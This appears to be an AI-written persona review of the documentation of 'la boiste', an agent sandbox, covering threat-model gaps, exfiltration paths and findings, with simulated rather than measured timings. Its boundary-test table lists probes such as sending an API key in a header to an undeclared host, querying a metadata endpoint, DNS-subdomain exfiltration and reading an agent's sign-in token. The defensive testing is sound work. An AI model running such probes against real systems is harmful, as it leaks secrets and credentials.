# Report: Inès, application security engineer (run 202612231728, round 4)

Saved to `/tmp/lb-dr-runner/out-202612231728-4/ines.md`.

## 0. Context check

1. Before you read the clean copy, did your context contain notes about la boiste? **No.** It held the user's general instructions, with nothing about this project. During the work, the tool harness injected `repo/AGENTS.md` when I opened a file of `docs/`. I did not use it for the findings.
2. Did you read a file outside `<WS>`? **No.** I listed the report folder, and wrote this report there.

**Limits of this report**

- `<WS>/replays/` is **empty**. Every step of stage B is a replay gap, and no output of a real run was compared with the documentation.
- Minutes are estimates from word counts, for the order in which Inès reads. I loaded several pages in batches, so the log is a simulation, not a measurement.
- I opened some passages only to check a finding (`SECURITY.md`, `docs/architecture.md`, `how-to-sign-in-to-claude-code.md`, `how-to-remove-a-sandbox.md`, and the start of experiment 05). They are not in the log.

## 1. Verdict

"This is one of the more honest threat models I have read for a tool like this, and my Boistefile passed the first time. But the page for my exact case leaves out the two things that would hurt me: hostile code can steal the Claude token, and it tells me to run hostile install scripts in a builder that all my environments share."

## 2. Scores

**Doc score: 7/10**

| Sub-score | /10 | Reason |
|---|---|---|
| Goal | 6 | Stage A is done at about minute 49. The decision (residual paths, verified or assumed) ends at about minute 84, over the budget of 60. |
| Ease | 7 | The links are good. The answer for "untrusted repository" is spread over at least 7 pages. |
| Clarity | 7 | Limits are precise and honest. One false statement about ports, some summaries stronger than their evidence, and one contradiction. |
| Time | 6 | The security model (5,526 words) and the verification page (6,374 words) take about 40 minutes together. |

**Product confidence: 5/10.** I would use it this week for semi-trusted code, not for code that I believe is hostile. What limits it:

- No test tries an escape, and the code of msb was not audited (stated).
- The blocked paths and "no route to the Host" were tested with a prototype, "not repeated with `la-boiste`".
- The Daemon code that parses data from the sandbox has no line-by-line review and no fuzz test (stated).
- Not verified: a real agent session with a placeholder, Claude Code with an API key placeholder, an MCP tool call by an agent, HTTP/2 with a secret.
- Not known: whether an open build reaches the Host or the local network.
- No replay exists for any step of my scenario.

## 3. Reading log

| # | Page | Words | Read | Mode | Minutes, page change included |
|---|---|---|---|---|---|
| 1 | `README.md` | 1,466 | 1,466 | careful | 5.9 |
| 2 | `docs/security-model.md` | 5,526 | 4,000 + 1,526 | careful + skim | 18.7 |
| 3 | `docs/sandbox/how-to-work-on-an-untrusted-repository.md` | 242 | 242 | careful | 1.5 |
| 4 | `docs/getting-started.md`, step 2 | 2,212 | ~300 | skim | 0.9 |
| 5 | `docs/sandbox/secrets.md` | 2,859 | 1,000 + 1,859 | careful + skim | 7.2 |
| 6 | `examples/mcp-servers/` | ~1,400 | ~1,400 | skim | 2.5 |
| 7 | `docs/sandbox/network-reference.md` | 3,671 | 900 + 1,000 | careful + skim | 5.5 |
| 8 | `docs/verification.md` | 6,374 | 4,500 + 1,874 | careful + skim | 21.2 |
| 9 | `docs/sandbox/how-to-describe-the-access-of-an-environment.md` | 841 | 841 | skim | 1.7 |
| 10 | `docs/cli/commands.md`, no-forge section | 9,657 | ~330 | careful | 1.8 |
| 11 | `docs/sandbox/reference.md`, Builder | 3,788 | ~500 | skim | 1.2 |

| Total | Value |
|---|---|
| Reading, page changes included | 68.1 min |
| Searches | 4, 1.2 min |
| Returns | 3, 4.5 min |
| Actions: write the file 5, `check` and `plan` 2, write the stage B tests 4 | 11 min |
| **Total against the budget** | **about 84.8 min against 60: exceeded** |
| Time to the first concrete result (file passes `check`) | about 49 min, 7 different pages |
| Different pages | 11 |
| Wait time | 0 measured (no replay). The README says "The first build takes some minutes". |

**Path**: README → security model → untrusted repository guide → tutorial step 2 → secrets → MCP example → network reference → write, `check`, `plan` → verification → describe the access → commands (no forge) → sandbox reference (Builder). Returns:

1. Security model, "Channels that are not in `allowOutbound`": `plan` does not list them, so I compared the table with my file.
2. Untrusted repository guide: to see if it speaks of the sign-in token. It does not.
3. Secrets, "Limits": to compare the reflection limit with the verification rows.

**Hidden or late critical information**

- The builder is "1 for the Host, shared by all the environments". This is only in `docs/sandbox/reference.md:15`, a reference page that I opened last.
- "Verified with msb 0.8.5 and the prototype of experiment 09 (`lbhost`), not repeated with `la-boiste`" is only in the verification table. The security model and the README state the results with no such caveat.
- The MCP aggregator with a real agent tool call is not verified. The README does not list this in "Not verified, among others".

## 4. Assistant moments

One. Minute 60, in the middle of `docs/verification.md`. The file is valid, but the budget is used and the "verified or assumed" list is not finished. Inès types:

```text
I want to audit an untrusted third-party repository with an agent in "la boiste" (current folder): Claude Code, an API key of a service that the agent uses without reading it, an MCP server, minimal network. Write the Boistefile, validate it, and list the exfiltration paths that remain according to the documentation. Separate what is verified from what is assumed.
```

What an assistant can get wrong:

- It copies the tutorial file, which keeps `registry.npmjs.org` open at run time (class A).
- It reads the clean output of `check` and `plan` as the full list of paths. The channels are not in the text output.
- It omits `build.allowOutbound`. Nothing in `check` or `plan` then says that the build is open.

## 5. Stage A: success

Files, in `<WS>/work/ines/`:

- `audit/Boistefile.cue` and `audit/memory/Dockerfile`: main file. Claude Code, `SERVICE_API_KEY` as a placeholder with `sendTo: ["api.example.com"]`, the `memory` MCP server with no egress, `strict: true`, no forge, no npm at run time.
- `variant-mcp-secret/Boistefile.cue`: Claude Code with an `ANTHROPIC_API_KEY` placeholder and only `api.anthropic.com:443`, and the service token in the MCP server only.
- `openbuild/Boistefile.cue`: the same as the variant, without `build.allowOutbound`.

The key file holds a fake value.

| File | `check` | `plan` |
|---|---|---|
| `audit` | exit 0, "8 passed, 1 skipped" | exit 0, "Plan: 5 to add, 0 to change, 0 to remove, 2 to build." |
| `variant-mcp-secret` | exit 0, "8 passed, 1 skipped" | "Plan: 4 to add, 0 to change, 0 to remove, 1 to build." |
| `openbuild` | "8 passed, 1 skipped", no warning | The only build text is "to build". No mention of the open network. |

The plan of `audit` shows what I want: four hosts in `allow_outbound` (three for Claude, one for the service), the secret with its source and `send_to` and no value, and the volumes marked `# writable`.

**What I guessed**

1. An MCP server with no `allowOutbound` has no egress. The plan shows no `allow_outbound` line for `mcp "memory"`, and does not say "none". The rule "Default: Deny" supports the guess. For a build, the same absence means the opposite: everything is open.
2. `strict: true` is active. The plan shows nothing when strict is on (documented).
3. The memory server works with a 1G disk volume. The example uses 2G.

## 6. Stage B: commands in order

No replay exists, so the column "Replay" is "gap" for each row.

| # | Command | What the documentation says to expect | Test that I would run | Replay |
|---|---|---|---|---|
| 1 | `git clone <url> ~/audit-src` on the Host, no editor | Untrusted guide, step 1 | None | gap |
| 2 | `la-boiste start`, read the changes, `y` | Some minutes of build, a possible keychain question ("Always Allow") | Compare the approved diff with `plan` | gap |
| 3 | `la-boiste ssh audit -- git init --bare /home/agent/work/proj.git`, then on the Host `GIT_SSH_COMMAND="ssh -F ~/.local/state/la-boiste/audit/ssh_config" git push ssh://audit/home/agent/work/proj.git main` | Commands page, no-forge section. Verified by a manual run. | None | gap |
| 4 | `la-boiste ssh audit`, then `claude`, URL on the Host, code pasted | Verified by a manual run | Read the files of `~/.claude` as another process: the token is readable, as documented | gap |
| 5 | In the sandbox: `git clone ~/work/proj.git ~/work/proj`, then the test suite | Dependencies must be in the image ("not verified") | See the next table | gap |
| 6 | `claude mcp add --transport http --scope user boiste http://127.0.0.1:4483/mcp`, `claude mcp list` | "connected" is verified. This exact `add` line and a tool call by an agent are not. | `curl` the URL from the test suite: it must work, because there is no authentication | gap |
| 7 | `echo $SERVICE_API_KEY` | `LB_PH_SERVICE_API_KEY` | See the next table | gap |
| 8 | `git fetch --no-tags ssh://audit/home/agent/work/proj.git agent-work:agent-work` on the Host, with the same `GIT_SSH_COMMAND` | Verified by a manual run | Read the diff before checkout | gap |
| 9 | `la-boiste stop`, `la-boiste remove audit`, `la-boiste volume rm audit_work audit_claude audit_memory`. Revoke the Claude session at the provider. | Removal is documented. The revocation is in the secrets page, not in the untrusted guide. | `la-boiste volume ls` | gap |

Boundary tests, run as the hostile code:

| Test | Expected from the documentation |
|---|---|
| `curl https://example.org` | `Could not resolve host` (exit 6) |
| `curl https://1.1.1.1` | TLS reset (exit 35) |
| Domain fronting: allowed TLS name, other `Host` | exit 56, no answer |
| `curl http://169.254.169.254`, gateway, private range | No peer reached |
| `curl -6 https://[2606:4700:4700::1111]/` | exit 7 |
| DNS query for `<data>.api.example.com` | No answer, not forwarded upstream |
| `grep` for the value in `/proc/*/environ` and the files, as root | Not found. In this image the agent is not root, so this test needs another way to be root. |
| `curl -H "X-T: $SERVICE_API_KEY" https://example.org` | Refused |
| `curl -sS -i -H "X-Lb-Check: $SERVICE_API_KEY" https://api.example.com/<path> \| grep -i x-lb-check` | No line. A line means that the host reflects the real value. |

## 7. Replay gaps

| Command | Situation | What I need to see |
|---|---|---|
| `la-boiste start` | First start, managed image and one Dockerfile MCP server | Duration, questions, keychain prompt, end message |
| No-forge `git push` and `git fetch` | Repository cloned on the Host | Output, host key message |
| `claude` sign-in | First session | URL, paste, result |
| Test suite with dependencies from the image | Sandbox with no registry | That it runs, and how the dependencies get into the image |
| `claude mcp add` and one tool call | `memory` server, Claude Code session | The tool answer in the agent |
| `echo $SERVICE_API_KEY` and a request to the service | Real agent session with a placeholder | Placeholder in the sandbox, request accepted by the service |
| Claude Code with `ANTHROPIC_API_KEY` in `secrets` | Only `api.anthropic.com:443` open | One prompt that works, or the refusal message |
| The blocked-path tests of section 6 | `la-boiste`, not the prototype | The same exit codes as `network-reference.md` |
| `RUN` step that connects to the Host and to a private address | Open build, then closed build | Whether the connection works |
| `lsof -nP -iTCP -sTCP:LISTEN` on the Host | Environment and builder running | Each listening port and its bind address |

## 8. Answers to the questions

### 8.1 Trust boundaries and assumptions

- **Boundaries**: the MicroVM, the msb network filter outside it, and one vsock channel to the Daemon in place of a route to the Host.
- **Trusted**: the Host and each process of the user, msb (it also holds the real secrets and sees HTTPS in clear text), the hypervisor, and the allowed hosts.
- **Attacker**: the code in the sandbox and hostile MCP servers.
- **My reading**: msb is one component behind the isolation, the filter and the secrets. A defect in msb breaks all three. The page gives the facts but does not draw this conclusion.

### 8.2 Exfiltration paths that remain, for my file

| Path | State |
|---|---|
| Allowed hosts | `api.anthropic.com`, `claude.ai` and `platform.claude.com` are class A: hostile code can upload the repository to its own account. `api.example.com`: ask its owner. |
| Sign-in token of Claude Code | Readable by each process, so also by the test suite. It can go out through a class A host. |
| Secret | Not readable, but usable at the declared host while the sandbox runs. Readable if the host reflects a header. |
| MCP | Any process can call any tool, with no authentication. My `memory` server has no egress, but its volume keeps data that hostile code wrote. |
| SSH agent | No path: no `git.sign`, so no filter. |
| Registry proxy | No path: no container engine and no `toolset.registries`. |
| DNS | Undeclared names and random subdomains are not forwarded (verified with strict mode on). |
| Volumes | Files that run code on the Host if a Host tool opens them. Hooks in `claude` persist for the next session. |
| Control path | Output chosen by root in the sandbox reaches the Daemon and my terminal. |
| Build | Class A hosts (`github.com`, `registry.npmjs.org`) are open to `RUN` steps, plus two Alpine mirrors. The builder is shared by all environments. |
| Daemon | Code of la boiste with the rights of the user, reachable from the sandbox, not reviewed line by line. |

### 8.3 Verified and assumed

Verified, with quotes from `docs/verification.md`:

- Line 104, blocked paths: "Verified with msb 0.8.5 and the prototype of experiment 09 (`lbhost`), not repeated with `la-boiste`".
- Line 105, no route to the Host or private addresses: the same status.
- Line 115, DNS: "Only the declared name `github.com` reached the server." Not known: "strict mode off, other rule sets".
- Line 139, placeholders: "With a simulated agent, the real value reaches the allowed host [...] Root finds no real value. Another host gets nothing."
- Line 143, `git` over HTTPS: "Only this case is verified: not an agent session, not the reflection of the real value."
- Line 120, code in and out with no forge: "Verified: manual run on 2026-12-23".
- Line 192, the sign-in of Claude Code and a session with a prompt: "Verified: manual run on 2026-12-23".

Assumed or not verified:

- Line 141, "Secret placeholders in a real agent session, with a real GitHub token.": "Not verified".
- Line 144, Claude Code with an API key placeholder: "Not verified."
- Line 147, "A wildcard in `sendTo`, and HTTP/2.": "Not verified".
- Lines 165 to 167, the aggregator, the registry proxy and the SSH agent filter: "Not verified: no line-by-line review", and "no fuzz test".
- Line 68, "An open build cannot reach the Host and the local network.": "Not verified".
- Line 195, an agent on the aggregator: "Partly verified: `claude mcp list` shows the aggregator as connected".
- `docs/security-model.md:45`: "no test tries an escape".

All of this is one Mac, and "Each ran once."

### 8.4 What I require before I run really hostile code

1. The blocked-path and no-route tests repeated with `la-boiste`.
2. A Claude account or API key that I can revoke, and revocation after the audit.
3. Dependencies never installed in the shared builder, or the builder removed before and after (`msb remove --force lb-builder`).
4. No other environment with valuable data running at the same time: isolation against a hostile agent is "not tested".
5. For code that I believe is malware: a separate machine. The documentation puts escapes out of scope, and I accept that.

### 8.5 Promises stronger than their evidence

- README, "The sandbox has no route to the Host" and "root in the sandbox cannot change the filter": evidence from a prototype, one run.
- `security-model.md:53`, "The filter blocks the usual ways around a domain filter": same evidence, no caveat on the page.
- `security-model.md:61`, "But one loopback port exists": false (finding 3).

### 8.6 Contradictions

- `verification.md:127` says of the aggregator URL with the `memory` server "The call of the aggregator on `127.0.0.1:4483`: not tested." Line 196 says that `curl` and `mcpdo` clients list the tools and "the `memory` server is real", "Verified". They can be two different runs, but the page does not say so.
- `security-model.md:61` says that one loopback port exists. Line 133 of the same page describes the port of an HTTP MCP server on `127.0.0.1`.

### 8.7 Facts missing from the README

- The network isolation results come from a prototype.
- No agent has called an MCP tool in a test.
- The builder is shared by all the environments.
- The link to the untrusted repository guide is inside the bullet about volumes, not in "Documentation".

### 8.8 Security claims checked in the Go code (6 of 6)

| Claim | What the code shows |
|---|---|
| The SSH agent filter lists and signs with the declared keys only | Holds. `internal/runtime/sshagent/filter.go` filters `List` and refuses `SignWithFlags` for another key. The unit test covers list, sign, add and remove-all. |
| "one loopback port exists" | **False.** An HTTP MCP server publishes a port (`internal/toolset/mcp/vm.go:139`). The builder publishes `buildkitd` on a free Host port (`internal/image/builder.go:237`), with `--addr tcp://0.0.0.0:1234` and no TLS option. |
| The `ssh_config` of the state directory forwards nothing | Holds. `internal/environment/lifecycle.go:427` writes no forward option. It also sets no explicit `ForwardAgent no`. |
| Rebind protection and "block and log" are set explicitly for a closed network | Holds. `internal/runtime/msb/config.go:223-234`. |
| With no build list, the build is open | Holds. `netOf` in `internal/image/builder.go` starts from `Open: true`. |
| The Daemon runs only approved commands | Consistent: the Daemon gets `approval.Runner(dir)` (`internal/cli/daemon.go:27`), and the set is `approved.json` in the state directory. I did not read the body of `Runner`. |

## 9. Journal

| Minute | What happens |
|---|---|
| 0 to 6 | README. "What stays open" next to "What it protects" reassures me. |
| 6 to 25 | Security model. Clear attacker, clear assumptions. I like the class A table. I note "one loopback port" and doubt it, because the page speaks of the MCP port later. |
| 25 to 26 | The untrusted repository guide. This is my case. Short, but it says nothing about the Claude token, and step 4 worries me. |
| 26 to 42 | Tutorial file, secrets, MCP example, strict mode. |
| 42 to 49 | I write the file. `check` and `plan` pass the first time. |
| 49 to 60 | Verification table. "not repeated with `la-boiste`" on the two most important rows surprises me. Budget used. |
| 60 to 71 | I finish the table. Honest rows about the missing review and fuzz tests. |
| 71 to 85 | Access guide, no-forge flow, Builder. I find that the builder is shared. I write my boundary tests. |

## 10. Findings

1. `[severity: important]` `[type: doc]` `docs/sandbox/how-to-work-on-an-untrusted-repository.md:12-19`
   - What happened: the eight steps do not say that the hostile code can read the sign-in token of Claude Code and send it to a Claude host. No step says to use a separate account or to revoke the session. The page only links to "What stays open".
   - Expected: the main residual risk of this scenario, in the page for this scenario.
   - Fix: add a step before `start` ("the code that you run can read this token: use an account or a key that you can revoke") and a revocation in step 8, with a link to `secrets.md#sign-in-of-an-agent-cli`.

2. `[severity: important]` `[type: doc]` `docs/sandbox/how-to-work-on-an-untrusted-repository.md:15`
   - What happened: "If the test suite needs dependencies, install them in the image build, so that the sandbox needs no registry at run time (not verified)." Install scripts of an untrusted repository then run in the builder, which is "1 for the Host, shared by all the environments" (`docs/sandbox/reference.md:15`), keeps a layer cache, stays on after the build, and reaches class A hosts. The security model does not name the shared builder as a risk.
   - Expected: the cost of this step, next to the step.
   - Fix: say that hostile install scripts run in the shared builder, tell the reader to use a closed build list and to run `msb remove --force lb-builder` before and after, and add the shared builder to Known limits.

3. `[severity: important]` `[type: doc]` `docs/security-model.md:61`
   - What happened: "In the other direction, no port is open outside the Host. But one loopback port exists: msb binds the SSH port of each sandbox on `127.0.0.1` of the Host." The code also publishes the port of an HTTP MCP server and the `buildkitd` port of the builder, without TLS. I found no mention of the builder port in the documentation. The code binds the MCP port to `127.0.0.1` explicitly, but not the builder port, so I cannot confirm its bind address.
   - Expected: the full list of the listening ports, with the bind address of each one.
   - Fix: list the three ports here and in the Channels table, and state the bind address of the builder port after a check with `lsof`.

4. `[severity: important]` `[type: doc]` `docs/security-model.md:53` and `README.md`, "What it protects"
   - What happened: "The filter blocks the usual ways around a domain filter" and "The sandbox has no route to the Host" have no caveat. `docs/verification.md:104` and `:105` say "Verified with msb 0.8.5 and the prototype of experiment 09 (`lbhost`), not repeated with `la-boiste`".
   - Expected: the two central claims to carry the limit of their evidence.
   - Fix: add "tested once with a prototype, not repeated with `la-boiste`" to both places, and to the README Status.

5. `[severity: important]` `[type: replay-gap]` `docs/verification.md:104-105`
   - What happened: the isolation claims were not repeated with the product.
   - Expected: a run of the blocked-path tests in a sandbox that `la-boiste start` made.
   - Fix: record a replay of the boundary tests of section 6.

6. `[severity: important]` `[type: product]` `la-boiste check` and `la-boiste plan`, with no `build.allowOutbound`
   - What happened: for `openbuild`, `check` prints "8 passed, 1 skipped" with no warning, and `plan` has no `build_allow_outbound` line. An absent list means "closed" for an MCP server and "whole public Internet" for a build. The documentation gives the rule, but the output that the user approves does not.
   - Expected: the approval screen shows an open build network.
   - Fix: print `build_allow_outbound = open (whole public Internet)` in `plan` and a warning in `check`.

7. `[severity: important]` `[type: replay-gap]` `docs/verification.md:141`, `:144`, `:195`
   - What happened: a placeholder in a real agent session, Claude Code with an API key placeholder, and an MCP tool call by an agent are not verified. They are the center of my scenario.
   - Expected: one real run of each.
   - Fix: record a replay with Claude Code, one placeholder and one call to a tool of the `memory` server.

8. `[severity: minor]` `[type: doc]` `docs/sandbox/how-to-work-on-an-untrusted-repository.md:13`
   - What happened: "Do not add a forge host. Start from [Your first sandbox with Claude Code]". That file opens `registry.npmjs.org:443` at run time (`boiste.mise.npm`), a class A host. The step names only the forge host.
   - Expected: a closed starting file.
   - Fix: add "and remove `boiste.mise.npm` from `allowOutbound` of the sandbox", or give a complete closed Boistefile in the guide.

9. `[severity: minor]` `[type: doc]` `docs/verification.md:127` and `:196`
   - What happened: "The call of the aggregator on `127.0.0.1:4483`: not tested." and "`curl` and `mcpdo` clients list the prefixed tools, prompts and resources; the `memory` server is real." marked "Verified".
   - Expected: one status, or the difference between the two runs.
   - Fix: say in line 127 that the call was not part of that run, and link to line 196.

10. `[severity: minor]` `[type: doc]` `README.md`, Status
    - What happened: "Not verified, among others: Linux, an ADE other than Orca, the sign-in of Codex, a real agent session with a placeholder." The MCP tool call by an agent is missing.
    - Expected: the gap in the list, because the README presents MCP servers as a reason for the project.
    - Fix: add "an MCP tool call by an agent".

11. `[severity: minor]` `[type: doc]` `docs/cli/commands.md`, "Files and code in and out with no forge"
    - What happened: "Verified: manual run on 2026-12-23 (see [Verification status](../verification.md#daemon-storage-and-ade))". The row is in the Network section (`docs/verification.md:120`).
    - Expected: a link to the section that holds the evidence.
    - Fix: change the anchor to `#network`.

12. `[severity: minor]` `[type: product]` `la-boiste plan`, MCP server with no egress
    - What happened: the block `mcp "memory"` has no `allow_outbound` line. The reader must know that absent means closed.
    - Expected: an explicit empty list.
    - Fix: print `allow_outbound = []   # no egress`.

13. `[severity: minor]` `[type: maintainer-decision]` `docs/verification.md:165-167`
    - What happened: the three Daemon services that read data from the sandbox have "no line-by-line review" and no fuzz test, and they run with the rights of the user. The documentation says so.
    - Expected: nothing more from the documentation. This limits my product confidence.
    - Fix: decide if a review or a fuzz test of the MCP aggregator comes before a wider announcement.

## 11. What works well

- The attacker is named in one sentence, and the assumptions have their own section.
- "Channels that are not in `allowOutbound`", with the column "Exists when", lets me remove the paths that my file does not open.
- The class A and class B table of hosts. It says plainly that GitHub, npm and the Claude hosts are exfiltration paths.
- The reflection limit of the placeholders is stated in the README, the security model and the secrets page, with a command to test it.
- The verification page separates "Verified" from "Not verified", and gives the action that can verify each open item.
- The statement that an ID "proves that the thing was named, not that a human read it".
- `check` and `plan` accepted a file made from the documentation at the first try, and `plan` never shows a secret value.
- The untrusted repository guide exists, is short, and has the right order. It needs the two warnings of findings 1 and 2.
